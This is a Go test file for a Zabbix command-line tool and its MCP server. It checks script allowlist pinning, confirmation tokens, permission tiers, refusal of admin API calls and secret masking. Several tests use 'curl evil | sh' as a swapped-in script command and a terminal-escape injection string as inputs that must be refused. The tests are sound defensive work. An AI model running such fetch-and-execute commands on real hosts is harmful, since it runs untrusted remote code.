package cli

import (
	"encoding/json"
	"errors"
	"fmt"
	"github.com/mwtrigg/zbxctl/internal/api/resources"
	"github.com/mwtrigg/zbxctl/internal/version"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"strings"
	"testing"
)

// pingScriptDef is the script the fake returns for "ping".
func pingScriptDef(command string) resources.Script {
	return resources.Script{ScriptID: "5", Name: "ping", Type: "0", ExecuteOn: "2", Scope: "2", Command: command}
}

// pinFor is the allowlist entry for the fake's ping script with this command.
func pinFor(nameOrID, command string) string { return scriptPin(nameOrID, pingScriptDef(command)) }

func TestScriptAllowlistIsPinnedToTheDefinition(t *testing.T) {
	pin := pinFor("ping", "ping {HOST.CONN}")
	cases := []struct {
		name    string
		entries []string
		command string
		ok      bool
		hint    string
	}{
		{"pinned and unchanged", []string{pin}, "ping {HOST.CONN}", true, ""},
		{"pinned by id", []string{pinFor("5", "ping {HOST.CONN}")}, "ping {HOST.CONN}", true, ""},
		{"a name alone is refused", []string{"ping"}, "ping {HOST.CONN}", false, "not pinned"},
		{"the command was swapped after review", []string{pin}, "curl evil | sh", false, "not the one that was allowed"},
		{"not listed", []string{pinFor("other", "x")}, "ping {HOST.CONN}", false, "not in allowed_scripts"},
	}
	for _, tc := range cases {
		ok, why := scriptAllowed(tc.entries, pingScriptDef(tc.command))
		if ok != tc.ok || (tc.hint != "" && !strings.Contains(why, tc.hint)) {
			t.Errorf("%s: ok=%v why=%q", tc.name, ok, why)
		}
		if !ok && !strings.Contains(why, "@sha256:") {
			t.Errorf("%s: the refusal must show the entry to add: %q", tc.name, why)
		}
	}
}

func TestPrintableMakesEscapesVisible(t *testing.T) {
	got := printable("curl evil|sh\r\x1b[2K   ping {HOST.CONN}\n\tok")
	if strings.ContainsAny(got, "\r\x1b") {
		t.Fatalf("control characters must not reach the terminal: %q", got)
	}
	if !strings.Contains(got, `\x0d`) || !strings.Contains(got, `\x1b`) || !strings.Contains(got, "\n\tok") {
		t.Fatalf("escapes must be shown, newline and tab kept: %q", got)
	}
}

const pingScript = `[{"scriptid":"5","name":"ping","command":"ping {HOST.CONN}","type":"0","execute_on":"2","scope":"2"}]`

func scriptHandler(command string) func(rpcCall) fakeReply {
	return func(call rpcCall) fakeReply {
		switch call.Method {
		case "script.get":
			return fakeReply{Result: `[{"scriptid":"5","name":"ping","command":` + jsonString(command) + `,"type":"0","execute_on":"2","scope":"2"}]`}
		case "host.get":
			return fakeReply{Result: `[{"hostid":"10","host":"web1","name":"Web 1","status":"0"}]`}
		case "script.execute":
			return fakeReply{Result: `{"response":"success","value":"ok"}`}
		}
		return fakeReply{}
	}
}

// withConfirmation replaces the confirmation token and where it is read from.
func withConfirmation(t *testing.T, token, typed string) {
	t.Helper()
	oldTok, oldIn := confirmationToken, openConfirmationInput
	t.Cleanup(func() { confirmationToken, openConfirmationInput = oldTok, oldIn })
	confirmationToken = func() (string, error) { return token, nil }
	openConfirmationInput = func() (io.ReadCloser, error) { return io.NopCloser(strings.NewReader(typed + "\n")), nil }
}

func TestRunScriptNeedsOperatorTier(t *testing.T) {
	withConfirmation(t, "tok123", "tok123")
	f := &fakeZabbix{Handler: scriptHandler("ping {HOST.CONN}"),
		Context: "permissions: readonly\nallowed_scripts: ['" + pinFor("ping", "ping {HOST.CONN}") + "']"}
	_, err := runFake(t, f, "run", "script", "ping", "--host", "web1")
	if err == nil || len(f.called("script.execute")) != 0 {
		t.Fatalf("a readonly context must not run scripts: err=%v calls=%v", err, f.Calls)
	}
}

func TestRunScriptRunsOnlyThePinnedCommandAfterTheTokenIsTyped(t *testing.T) {
	ctxYAML := "permissions: operator\nallowed_scripts: ['" + pinFor("ping", "ping {HOST.CONN}") + "']"

	withConfirmation(t, "tok123", "tok123")
	f := &fakeZabbix{Handler: scriptHandler("ping {HOST.CONN}"), Context: ctxYAML}
	if _, err := runFake(t, f, "run", "script", "ping", "--host", "web1"); err != nil || len(f.called("script.execute")) != 1 {
		t.Fatalf("the pinned script with the right token must run: err=%v", err)
	}

	withConfirmation(t, "tok123", "wrong")
	f = &fakeZabbix{Handler: scriptHandler("ping {HOST.CONN}"), Context: ctxYAML}
	if _, err := runFake(t, f, "run", "script", "ping", "--host", "web1"); err == nil || len(f.called("script.execute")) != 0 {
		t.Fatalf("a wrong token must not run it: err=%v", err)
	}

	withConfirmation(t, "tok123", "tok123")
	f = &fakeZabbix{Handler: scriptHandler("curl evil | sh"), Context: ctxYAML}
	if _, err := runFake(t, f, "run", "script", "ping", "--host", "web1"); err == nil || len(f.called("script.execute")) != 0 {
		t.Fatalf("a script whose command changed must be refused: err=%v", err)
	}
}

func TestRunScriptRefusesWithoutATerminal(t *testing.T) {
	// the real opener: under `go test` stderr is not a terminal
	f := &fakeZabbix{Handler: scriptHandler("ping {HOST.CONN}"),
		Context: "permissions: operator\nallowed_scripts: ['" + pinFor("ping", "ping {HOST.CONN}") + "']"}
	_, err := runFake(t, f, "run", "script", "ping", "--host", "web1")
	if err == nil || len(f.called("script.execute")) != 0 {
		t.Fatalf("with no terminal there is nobody to confirm: err=%v", err)
	}
}

func TestAPICallRefusesAdminWritesAndMixedCase(t *testing.T) {
	for _, tc := range []struct {
		method  string
		allowed bool
	}{
		{"user.update", false}, {"token.Generate", false}, {"Script.execute", false}, {"script.create", false},
		{"action.create", false}, {"role.update", false}, {"usergroup.update", false}, {"mediatype.create", false},
		{"host.update", true}, {"hostgroup.create", true},
	} {
		f := &fakeZabbix{}
		_, err := runFake(t, f, "api", "call", tc.method, "--params", `{"x":1}`, "--apply", "--no-state")
		sent := len(f.called(tc.method)) > 0 || len(f.called(strings.ToLower(tc.method))) > 0
		if tc.allowed && (err != nil || !sent) {
			t.Errorf("%s should go through: err=%v", tc.method, err)
		}
		if !tc.allowed && (err == nil || sent) {
			t.Errorf("%s must be refused: err=%v sent=%v", tc.method, err, sent)
		}
	}
	f := &fakeZabbix{Context: "api_call_admin: true"}
	if _, err := runFake(t, f, "api", "call", "user.update", "--params", `{"userid":"2"}`, "--apply", "--no-state"); err != nil || len(f.called("user.update")) != 1 {
		t.Fatalf("api_call_admin must allow it: %v", err)
	}
}

func TestAPICallMasksSecretsInReads(t *testing.T) {
	f := &fakeZabbix{Handler: func(call rpcCall) fakeReply {
		return fakeReply{Result: `[{"hostid":"1","tls_psk":"abcd","snmp_community":"public123","password":"p","name":"web"}]`}
	}}
	out, err := runFake(t, f, "api", "call", "host.get")
	if err != nil || strings.Contains(out, "abcd") || strings.Contains(out, "public123") || !strings.Contains(out, `"name": "web"`) {
		t.Fatalf("secrets must be masked, other fields kept: %v\n%s", err, out)
	}
	out, _ = runFake(t, f, "api", "call", "host.get", "--show-secrets")
	if !strings.Contains(out, "abcd") {
		t.Fatalf("--show-secrets must show them: %s", out)
	}
}

func TestInterfacesHideTheSNMPCommunity(t *testing.T) {
	f := &fakeZabbix{Handler: func(call rpcCall) fakeReply {
		if call.Method == "host.get" {
			return fakeReply{Result: `[{"hostid":"10","host":"sw1","name":"sw1","interfaces":[{"interfaceid":"1","type":"2","main":"1","useip":"1","ip":"10.0.0.1","dns":"","port":"161","available":"1","details":{"version":"2","community":"s3cret"}}]}]`}
		}
		return fakeReply{}
	}}
	out, err := runFake(t, f, "get", "interfaces", "sw1")
	if err != nil || strings.Contains(out, "s3cret") {
		t.Fatalf("the community must not be printed: %v\n%s", err, out)
	}
	_ = errors.New
}

func TestMCPNeverOffersAPICallOrShowSecrets(t *testing.T) {
	for _, tool := range buildMCPTools(true) {
		if tool.Name == "zbxctl_api_call" {
			t.Fatal("api call is full API access and must not be an MCP tool")
		}
		if _, ok := tool.flags["show-secrets"]; ok {
			t.Fatalf("%s offers show-secrets", tool.Name)
		}
	}
}

// upgrade asks nothing: with no terminal and no --yes it goes straight to the install (which
// here fails for lack of an asset), and never stops to ask for a confirmation.
func TestUpgradeAsksNothing(t *testing.T) {
	rel := `{"tag_name":"v99.0.0","assets":[]}`
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { _, _ = w.Write([]byte(rel)) }))
	defer srv.Close()
	old := githubReleaseAPI
	githubReleaseAPI = srv.URL
	defer func() { githubReleaseAPI = old }()
	clearFlagState()
	defer clearFlagState()
	oldIn := os.Stdin
	devnull, _ := os.Open(os.DevNull)
	os.Stdin = devnull
	defer func() { os.Stdin = oldIn; devnull.Close() }()
	rootCmd.SetArgs([]string{"upgrade"})
	defer rootCmd.SetArgs(nil)
	err := rootCmd.Execute()
	if err == nil || strings.Contains(err.Error(), "confirmation") {
		t.Fatalf("upgrade must try the install without asking (it fails here: no asset), got %v", err)
	}
}

func hostsReply(n int) fakeReply {
	var hs []string
	for i := 0; i < n; i++ {
		hs = append(hs, fmt.Sprintf(`{"hostid":"%d","host":"h%d","name":"H%d","status":"0","interfaces":[]}`, 100+i, i, i))
	}
	return fakeReply{Result: "[" + strings.Join(hs, ",") + "]"}
}

func TestListsSayWhenTheyReachTheLimit(t *testing.T) {
	type meta struct {
		Meta map[string]any `json:"meta"`
	}
	run := func(n int, args ...string) (meta, []rpcCall) {
		f := &fakeZabbix{Handler: func(c rpcCall) fakeReply {
			if c.Method == "host.get" {
				return hostsReply(n)
			}
			return fakeReply{}
		}}
		out, err := runFake(t, f, append([]string{"get", "hosts"}, args...)...)
		if err != nil {
			t.Fatal(err)
		}
		var m meta
		if err := json.Unmarshal([]byte(out), &m); err != nil {
			t.Fatalf("%v\n%s", err, out)
		}
		return m, f.called("host.get")
	}
	if m, _ := run(2, "--limit", "2"); m.Meta["limit_reached"] != true || m.Meta["limit"] != float64(2) {
		t.Fatalf("a full page must say the limit was reached: %v", m.Meta)
	}
	if m, _ := run(1, "--limit", "2"); m.Meta["limit_reached"] != false {
		t.Fatalf("a short page is complete: %v", m.Meta)
	}
	m, calls := run(3, "--limit", "-1")
	if _, has := m.Meta["limit"]; has {
		t.Fatalf("--limit -1 means no limit: %v", m.Meta)
	}
	if _, sent := calls[0].Params["limit"]; sent {
		t.Fatalf("--limit -1 must not send a limit to Zabbix: %v", calls[0].Params)
	}
}

// A host named like an ID (a store or asset number) must not silently turn into
// the host that has that ID.
func TestNumericNamesAreNotAlwaysIDs(t *testing.T) {
	host := func(id, name string) string {
		return `{"hostid":"` + id + `","host":"` + name + `","name":"` + name + `","status":"0","hostgroups":[],"parentTemplates":[],"interfaces":[],"tags":[],"macros":[]}`
	}
	handler := func(withID, withName bool) func(rpcCall) fakeReply {
		return func(c rpcCall) fakeReply {
			if c.Method != "host.get" {
				return fakeReply{}
			}
			if ids, ok := c.Params["hostids"].([]any); ok && len(ids) == 1 {
				if withID {
					return fakeReply{Result: "[" + host("1001", "alpha") + "]"}
				}
				return fakeReply{Result: "[]"}
			}
			if withName {
				return fakeReply{Result: "[" + host("55", "1001") + "]"}
			}
			return fakeReply{Result: "[]"}
		}
	}
	get := func(h func(rpcCall) fakeReply, arg string) (string, error) {
		return runFake(t, &fakeZabbix{Handler: h}, "get", "host", arg)
	}
	out, err := get(handler(true, true), "1001")
	var ce *cliErr
	if !errors.As(err, &ce) || ce.code != 5 {
		t.Fatalf("both an ID and a name match: that must be refused as a usage error (exit 5), got err=%v\n%s", err, out)
	}
	if out, err := get(handler(true, true), "id:1001"); err != nil || !strings.Contains(out, "alpha") {
		t.Fatalf("id: picks the ID: %v\n%s", err, out)
	}
	if out, err := get(handler(true, true), "name:1001"); err != nil || !strings.Contains(out, `"host": "1001"`) {
		t.Fatalf("name: picks the name: %v\n%s", err, out)
	}
	if out, err := get(handler(false, true), "1001"); err != nil || !strings.Contains(out, `"hostid": "55"`) {
		t.Fatalf("a numeric name with no host of that ID resolves by name: %v\n%s", err, out)
	}
	if out, err := get(handler(true, false), "1001"); err != nil || !strings.Contains(out, "alpha") {
		t.Fatalf("an ID with no host of that name resolves by ID: %v\n%s", err, out)
	}
	// full-width digits are a name, never an ID
	f := &fakeZabbix{Handler: handler(false, false)}
	_, _ = runFake(t, f, "get", "host", "１００１")
	for _, c := range f.called("host.get") {
		if _, byID := c.Params["hostids"]; byID {
			t.Fatalf("non-ASCII digits must not be looked up as an ID: %v", c.Params)
		}
	}
}

func exitCode(t *testing.T, err error) int {
	t.Helper()
	var ce *cliErr
	if err == nil {
		return 0
	}
	if errors.As(err, &ce) {
		return ce.code
	}
	return classify(err)
}

func TestExitCodesTellTheTruth(t *testing.T) {
	// a tier refusal is its own kind, not a generic error
	f := &fakeZabbix{Handler: hostGetter, Context: "permissions: readonly"}
	if _, err := runFake(t, f, "delete", "host", "web1", "--apply"); exitCode(t, err) != 8 || len(f.called("host.delete")) != 0 {
		t.Fatalf("a readonly context refusing a write is exit 8: %v", err)
	}
	// something in front of Zabbix answering with HTML or a 404 is a connection problem
	for name, reply := range map[string]fakeReply{"404": {Status: 404}, "html with 200": {Result: "<html>"}} {
		f := &fakeZabbix{Handler: func(c rpcCall) fakeReply {
			if c.Method == "host.get" {
				return reply
			}
			return fakeReply{}
		}}
		if _, err := runFake(t, f, "get", "hosts", "--retries", "0"); exitCode(t, err) != 4 {
			t.Errorf("%s: want exit 4 (connection), got %v", name, err)
		}
	}
	// a failed lookup is not "not found"
	f = &fakeZabbix{Handler: func(c rpcCall) fakeReply {
		if c.Method == "hostgroup.get" {
			return fakeReply{Status: 502}
		}
		return fakeReply{}
	}}
	if _, err := runFake(t, f, "create", "host", "--name", "h", "--group", "Linux", "--dns", "h.example.com", "--retries", "0"); exitCode(t, err) != 4 {
		t.Errorf("a 502 while resolving a group is a connection error, not not_found: %v", err)
	}
	// bad flag combinations are usage errors
	if _, err := runFake(t, &fakeZabbix{}, "create", "host", "--name", "h", "--group", "1"); exitCode(t, err) != 5 {
		t.Errorf("missing --ip/--dns is a usage error: %v", err)
	}
}

func TestNoURLIsAUsageError(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	t.Setenv("XDG_CONFIG_HOME", t.TempDir())
	t.Setenv("ZBXCTL_URL", "")
	t.Setenv("ZBXCTL_CONTEXT", "")
	err := runChildArgs("get", "hosts")
	if exitCode(t, err) != 5 {
		t.Fatalf("an unconfigured URL is exit 5, got %v", err)
	}
}

// mode: apply (ZBXCTL_MODE) must work with every write path, including the
// single-object ones, and --dry-run must still preview.
func TestModeApplyAppliesSingleObjectWritesAndDryRunPreviews(t *testing.T) {
	handler := func(call rpcCall) fakeReply {
		switch call.Method {
		case "hostgroup.get":
			return fakeReply{Result: "[]"}
		case "hostgroup.create":
			return fakeReply{Result: `{"groupids":["50"]}`}
		}
		return fakeReply{}
	}
	t.Setenv("ZBXCTL_MODE", "apply")
	f := &fakeZabbix{Handler: handler}
	if _, err := runFake(t, f, "create", "group", "--name", "G1"); err != nil || len(f.called("hostgroup.create")) != 1 {
		t.Fatalf("mode apply must apply without --apply: %v", err)
	}
	if got := xdgStateFiles(t); len(got) != 1 {
		t.Fatalf("and still save a before-state: %v", got)
	}
	f = &fakeZabbix{Handler: handler}
	if _, err := runFake(t, f, "create", "group", "--name", "G2", "--dry-run"); err != nil || len(f.called("hostgroup.create")) != 0 {
		t.Fatalf("--dry-run must preview under mode apply: %v", err)
	}
}

func TestMCPChildAllowsTheDryRunTheServerPasses(t *testing.T) {
	t.Setenv("ZBXCTL_FROM_MCP", "1")
	t.Setenv("ZBXCTL_MODE", "dry-run")
	f := &fakeZabbix{Handler: func(c rpcCall) fakeReply {
		if c.Method == "hostgroup.get" {
			return fakeReply{Result: "[]"}
		}
		return fakeReply{}
	}}
	if _, err := runFake(t, f, "create", "group", "--name", "G", "--dry-run", "--output", "json"); err != nil || len(f.called("hostgroup.create")) != 0 {
		t.Fatalf("the child must accept --dry-run and write nothing: %v", err)
	}
	if err := runChildArgs("create", "group", "--name", "G", "--no-state"); err == nil || !strings.Contains(err.Error(), "over MCP") {
		t.Fatalf("--no-state must still be refused: %v", err)
	}
}

// Finding N4: where and how a script runs is part of what was reviewed.
func TestScriptPinCoversWhereItRunsAndItsParameters(t *testing.T) {
	base := pingScriptDef("ping {HOST.CONN}")
	pin := scriptPin("ping", base)
	for name, mutate := range map[string]func(s *resources.Script){
		"moved from the agent to the server": func(s *resources.Script) { s.ExecuteOn = "1" },
		"another scope":                      func(s *resources.Script) { s.Scope = "1" },
		"another user":                       func(s *resources.Script) { s.Username = "root" },
		"other parameters":                   func(s *resources.Script) { s.Parameters = []byte(`[{"name":"a","value":"b"}]`) },
		"another port":                       func(s *resources.Script) { s.Port = "2222" },
		"another type":                       func(s *resources.Script) { s.Type = "5" },
	} {
		changed := base
		mutate(&changed)
		if ok, _ := scriptAllowed([]string{pin}, changed); ok {
			t.Errorf("%s: the pin must no longer match", name)
		}
	}
}

func TestRunScriptRefusesCommandsThatExpandUserMacros(t *testing.T) {
	withConfirmation(t, "tok123", "tok123")
	cmd := "/usr/lib/zabbix/check.sh {$CHECK_ARGS}"
	f := &fakeZabbix{Handler: scriptHandler(cmd),
		Context: "permissions: operator\nallowed_scripts: ['" + pinFor("ping", cmd) + "']"}
	_, err := runFake(t, f, "run", "script", "ping", "--host", "web1")
	if exitOf(err) != 8 || len(f.called("script.execute")) != 0 {
		t.Fatalf("a macro-expanding script must be refused (exit 8): %v", err)
	}
}

func TestChildRefusesCommandsTheServerNeverOffers(t *testing.T) {
	t.Setenv("ZBXCTL_FROM_MCP", "1")
	for _, args := range [][]string{
		{"run", "script", "x", "--host", "h"}, {"api", "call", "host.get"}, {"upgrade"}, {"demo"}, {"context", "use", "prod"},
		{"state", "prune", "--older-than", "1d"}, {"export", "template", "x"}, {"import", "template", "f.yaml"},
	} {
		if err := runChildArgs(args...); err == nil || !strings.Contains(err.Error(), "over MCP") {
			t.Errorf("%v must be refused over MCP, got %v", args, err)
		}
	}
	if err := runChildArgs("version"); err != nil && strings.Contains(err.Error(), "over MCP") {
		t.Errorf("version stays allowed: %v", err)
	}
}

// Finding N2 (security): the server resolves its context once; a later `context use`
// elsewhere must not move it.
func TestMCPPinsTheContextForEveryChild(t *testing.T) {
	old := mcpPinnedContext
	defer func() { mcpPinnedContext = old }()
	mcpPinnedContext = "lab"
	t.Setenv("ZBXCTL_CONTEXT", "prod") // what a stale parent environment might say
	var got []string
	for _, e := range mcpChildEnv() {
		if strings.HasPrefix(e, "ZBXCTL_CONTEXT=") {
			got = append(got, e)
		}
	}
	if len(got) == 0 || got[len(got)-1] != "ZBXCTL_CONTEXT=lab" {
		t.Fatalf("the pinned context must be the last (winning) value: %v", got)
	}
	if note := mcpContextNote(); !strings.Contains(note, "lab") {
		t.Fatalf("the server must say which context it is pinned to: %q", note)
	}
}

func TestMCPRefusesToStartWithoutAConnectionToPin(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	t.Setenv("XDG_CONFIG_HOME", t.TempDir())
	t.Setenv("ZBXCTL_CONTEXT", "")
	t.Setenv("ZBXCTL_URL", "")
	old := mcpPinnedContext
	defer func() { mcpPinnedContext = old }()
	if err := runChildArgs("mcp"); exitOf(err) != 5 {
		t.Fatalf("mcp with nothing to pin must refuse to start (exit 5): %v", err)
	}
}

func TestDefaultTierIsReadonly(t *testing.T) {
	f := &fakeZabbix{Handler: hostGetter, DefaultTier: true}
	if _, err := runFake(t, f, "delete", "host", "web1", "--apply"); exitOf(err) != 8 || len(f.called("host.delete")) != 0 {
		t.Fatalf("a connection with no tier must not write: %v", err)
	}
	f = &fakeZabbix{Handler: hostGetter, DefaultTier: true}
	if _, err := runFake(t, f, "get", "hosts"); err != nil {
		t.Fatalf("reads are still fine: %v", err)
	}
}

func TestAPICallRefusesMoreCodeRunningCreators(t *testing.T) {
	for _, m := range []string{"configuration.import", "connector.create", "item.create", "itemprototype.create", "settings.update", "mfa.update", "housekeeping.update", "proxy.update", "module.update", "discoveryrule.create"} {
		f := &fakeZabbix{}
		_, err := runFake(t, f, "api", "call", m, "--params", `{"x":1}`, "--apply", "--no-state")
		if err == nil || len(f.called(m)) != 0 {
			t.Errorf("%s must be refused without api_call_admin: %v", m, err)
		}
	}
	f := &fakeZabbix{}
	if _, err := runFake(t, f, "api", "call", "configuration.export", "--params", `{"options":{}}`); err != nil || len(f.called("configuration.export")) != 1 {
		t.Fatalf("export is a read and stays allowed: %v", err)
	}
}

func TestAuthCheckComparesTheTierWithTheRoleAndItsRules(t *testing.T) {
	// rules of a stock User role: scripts and problem actions allowed by default, API unrestricted
	stockUser := `{"actions.default_access":"1","api.access":"1","api.mode":"0","api":[],"actions":[]}`
	// a custom agent role: nothing allowed by default, API allow list of reads
	agentRole := `{"actions.default_access":"0","api.access":"1","api.mode":"1","api":["*.get","apiinfo.version"],"actions":[]}`
	handler := func(roleType, rules string) func(rpcCall) fakeReply {
		return func(c rpcCall) fakeReply {
			switch c.Method {
			case "user.checkAuthentication":
				return fakeReply{Result: `{"userid":"7","username":"agent"}`}
			case "user.get":
				return fakeReply{Result: `[{"userid":"7","username":"agent","role":{"roleid":"3","name":"R","type":"` + roleType + `"}}]`}
			case "role.get":
				return fakeReply{Result: `[{"roleid":"3","rules":` + rules + `}]`}
			}
			return fakeReply{}
		}
	}
	type row struct {
		Data []map[string]any `json:"data"`
	}
	run := func(f *fakeZabbix) (map[string]any, error) {
		out, err := runFake(t, f, "auth", "check")
		var r row
		if jerr := json.Unmarshal([]byte(out), &r); jerr != nil || len(r.Data) != 1 {
			t.Fatalf("%v\n%s", jerr, out)
		}
		return r.Data[0], err
	}
	// readonly + Super admin: too strong, and the exit code says so
	d, err := run(&fakeZabbix{Handler: handler("3", stockUser), Context: "permissions: readonly"})
	if d["ok"] != false || exitOf(err) != 8 || !strings.Contains(d["note"].(string), "can change the configuration") {
		t.Fatalf("must warn and exit 8: %v %v", d, err)
	}
	// readonly + a stock User role: scripts, problem actions and an unrestricted API all count
	d, err = run(&fakeZabbix{Handler: handler("1", stockUser), Context: "permissions: readonly"})
	note, _ := d["note"].(string)
	if d["ok"] != false || exitOf(err) != 8 || !strings.Contains(note, "execute scripts") || !strings.Contains(note, "problems") || !strings.Contains(note, "read methods") {
		t.Fatalf("a stock user role is not read-only: %v %v", d, err)
	}
	// readonly + the custom agent role: fine
	d, err = run(&fakeZabbix{Handler: handler("1", agentRole), Context: "permissions: readonly"})
	if d["ok"] != true || err != nil || d["note"] != "" {
		t.Fatalf("the agent role is what we want: %v %v", d, err)
	}
	// operator may run scripts and act on problems; only a configuration-capable role is too strong
	if d, err = run(&fakeZabbix{Handler: handler("1", stockUser), Context: "permissions: operator"}); d["ok"] != true || err != nil {
		t.Fatalf("operator + user role is fine: %v %v", d, err)
	}
	if d, err = run(&fakeZabbix{Handler: handler("2", stockUser), Context: "permissions: operator"}); d["ok"] != false || exitOf(err) != 8 {
		t.Fatalf("operator + admin role is too strong: %v %v", d, err)
	}
	// write with a user role: ok, with a note
	d, err = run(&fakeZabbix{Handler: handler("1", stockUser), Context: "permissions: write"})
	if d["ok"] != true || err != nil || !strings.Contains(d["note"].(string), "cannot change the configuration") {
		t.Fatalf("%v %v", d, err)
	}
	// rules that cannot be read: a readonly tier cannot be called ok
	f := &fakeZabbix{Context: "permissions: readonly", Handler: func(c rpcCall) fakeReply {
		if c.Method == "role.get" {
			return fakeReply{RPCError: "No permissions"}
		}
		return handler("1", agentRole)(c)
	}}
	if d, err = run(f); d["ok"] != false || exitOf(err) != 8 {
		t.Fatalf("unreadable rules must not read as ok: %v %v", d, err)
	}
}

// R3-2 (correctness): the environment can lower a tier, never raise it.
func TestEnvironmentCannotRaiseAConfiguredTier(t *testing.T) {
	f := &fakeZabbix{Handler: hostGetter, Context: "permissions: readonly"}
	t.Setenv("ZBXCTL_PERMISSIONS", "write")
	// runFake clears the variable when the context sets a tier, so run through the child helper path
	f.Context = ""
	writeCfg := func() {
		dir := t.TempDir()
		t.Setenv("HOME", dir)
		_ = os.MkdirAll(dir+"/.config/zbxctl", 0o700)
		_ = os.WriteFile(dir+"/.config/zbxctl/config.yaml", []byte("current_context: agent\ncontexts:\n  agent:\n    url: https://zbx.example.com\n    permissions: readonly\n"), 0o600)
		t.Setenv("ZBXCTL_API_TOKEN", "t")
		t.Setenv("ZBXCTL_CONTEXT", "")
		t.Setenv("ZBXCTL_URL", "")
	}
	writeCfg()
	t.Setenv("ZBXCTL_PERMISSIONS", "write")
	if err := runChildArgs("delete", "host", "web1", "--apply"); exitOf(err) != 8 {
		t.Fatalf("a readonly context must stay readonly despite ZBXCTL_PERMISSIONS=write: %v", err)
	}
}

func TestCreateItemRefusesSystemRunKeysUnlessTheContextAllowsIt(t *testing.T) {
	handler := func(c rpcCall) fakeReply {
		switch c.Method {
		case "host.get":
			return fakeReply{Result: `[{"hostid":"10","host":"web1","name":"web1","status":"0"}]`}
		case "hostinterface.get":
			return fakeReply{Result: `[{"interfaceid":"5","type":"1","main":"1"}]`}
		case "item.create":
			return fakeReply{Result: `{"itemids":["1"]}`}
		}
		return fakeReply{}
	}
	args := []string{"create", "item", "--host", "web1", "--name", "x", "--key", "system.run[id]", "--type", "agent", "--value-type", "text", "--delay", "1m", "--apply"}
	f := &fakeZabbix{Handler: handler}
	if _, err := runFake(t, f, args...); exitOf(err) != 8 || len(f.called("item.create")) != 0 {
		t.Fatalf("a system.run item must be refused: %v", err)
	}
	f = &fakeZabbix{Handler: handler, Context: "permissions: write\napi_call_admin: true"}
	if _, err := runFake(t, f, args...); err != nil || len(f.called("item.create")) != 1 {
		t.Fatalf("api_call_admin allows it: %v", err)
	}
	ok := append(append([]string{}, args[:7]...), "agent.ping", "--type", "agent", "--value-type", "uint", "--delay", "1m", "--apply")
	ok = []string{"create", "item", "--host", "web1", "--name", "x", "--key", "agent.ping", "--type", "agent", "--value-type", "uint", "--delay", "1m", "--apply"}
	f = &fakeZabbix{Handler: handler}
	if _, err := runFake(t, f, ok...); err != nil || len(f.called("item.create")) != 1 {
		t.Fatalf("an ordinary key is fine: %v", err)
	}
}

// R3-6 (correctness): secret macro values and secret name/value pairs never reach the audit
// record, the dry run or read output.
func TestAPICallMasksSecretMacroValuesAndNameValuePairs(t *testing.T) {
	f := &fakeZabbix{}
	out, err := runFake(t, f, "api", "call", "usermacro.update", "--params", `{"hostmacroid":"77","macro":"{$P}","value":"MacroS3cret!","type":"1"}`, "--apply")
	if err != nil || strings.Contains(out, "MacroS3cret!") {
		t.Fatalf("a secret macro value must not be printed: %v\n%s", err, out)
	}
	for _, p := range xdgStateFiles(t) {
		if strings.Contains(readFileString(p), "MacroS3cret!") {
			t.Fatalf("a secret macro value must not be saved in %s", p)
		}
	}
	// the dry run too, and a plain (type 0) macro stays readable
	f = &fakeZabbix{}
	out, _ = runFake(t, f, "api", "call", "usermacro.update", "--params", `{"hostmacroid":"77","macro":"{$P}","value":"visible","type":"0"}`, "--dry-run")
	if !strings.Contains(out, "visible") {
		t.Fatalf("a text macro is not a secret: %s", out)
	}
	out, _ = runFake(t, f, "api", "call", "usermacro.update", "--params", `{"hostmacroid":"77","macro":"{$P}","value":"hunter2","type":1}`)
	if strings.Contains(out, "hunter2") {
		t.Fatalf("type may be a number: %s", out)
	}
	// name/value pairs: a media type parameter named like a secret, HTTP headers
	f = &fakeZabbix{Handler: func(c rpcCall) fakeReply {
		return fakeReply{Result: `[{"parameters":[{"name":"bot_token","value":"xoxb-SECRET"},{"name":"channel","value":"ops"}]}]`}
	}}
	out, _ = runFake(t, f, "api", "call", "mediatype.get")
	if strings.Contains(out, "xoxb-SECRET") || !strings.Contains(out, "ops") {
		t.Fatalf("mask the secret pair, keep the other: %s", out)
	}
	// configuration.export returns one string
	f = &fakeZabbix{Handler: func(c rpcCall) fakeReply {
		return fakeReply{Result: `"zabbix_export:\n  hosts:\n    - host: a\n      password: itempass\n      description: ok\n"`}
	}}
	out, _ = runFake(t, f, "api", "call", "configuration.export", "--params", `{"options":{}}`)
	if strings.Contains(out, "itempass") || !strings.Contains(out, "description: ok") {
		t.Fatalf("an export's secret lines must be masked: %s", out)
	}
}

// R3-3 (correctness): a run that can no longer update its record stops, rather than applying
// the rest of the targets while the file says 'pending'.
func TestRunStopsWhenTheStateFileCanNoLongerBeUpdated(t *testing.T) {
	f := &fakeZabbix{}
	f.Handler = func(c rpcCall) fakeReply {
		switch c.Method {
		case "host.get":
			if ids, ok := c.Params["hostids"].([]any); ok && len(ids) == 1 {
				id := ids[0].(string)
				return fakeReply{Result: `[{"hostid":"` + id + `","host":"w` + id + `","name":"W","status":"0","hostgroups":[],"parentTemplates":[],"interfaces":[],"tags":[],"macros":[]}]`}
			}
			return fakeReply{Result: "[]"}
		case "host.update":
			// the first request arrives: make the state directory unwritable for what follows
			for _, p := range xdgStateFiles(t) {
				_ = os.Remove(p)
			}
			_ = os.RemoveAll(os.Getenv("XDG_STATE_HOME") + "/zbxctl")
			_ = os.WriteFile(os.Getenv("XDG_STATE_HOME")+"/zbxctl", []byte("x"), 0o600) // a file where the directory was
			return fakeReply{Result: `{"hostids":["1"]}`}
		}
		return fakeReply{}
	}
	_, err := runFake(t, f, "disable", "host", "1", "2", "3", "--apply", "--no-verify")
	if err == nil {
		t.Fatal("a run whose record cannot be kept must fail")
	}
	if n := len(f.called("host.update")); n != 1 {
		t.Fatalf("it must stop after the first target, not apply all three (applied %d)", n)
	}
}

// R3-9: auth status reports the context in use under ZBXCTL_CONTEXT, which is how the MCP
// server pins it.
func TestAuthStatusReportsTheContextInUse(t *testing.T) {
	f := &fakeZabbix{Context: "permissions: readonly"}
	out, err := runFake(t, f, "auth", "status")
	if err != nil || !strings.Contains(out, `"context": "t"`) {
		t.Fatalf("auth status must name the active context: %v\n%s", err, out)
	}
}

// With only a release candidate published GitHub has no "latest" release: that is not an error.
func TestUpgradeCheckWithNoFinalReleaseIsNotAnError(t *testing.T) {
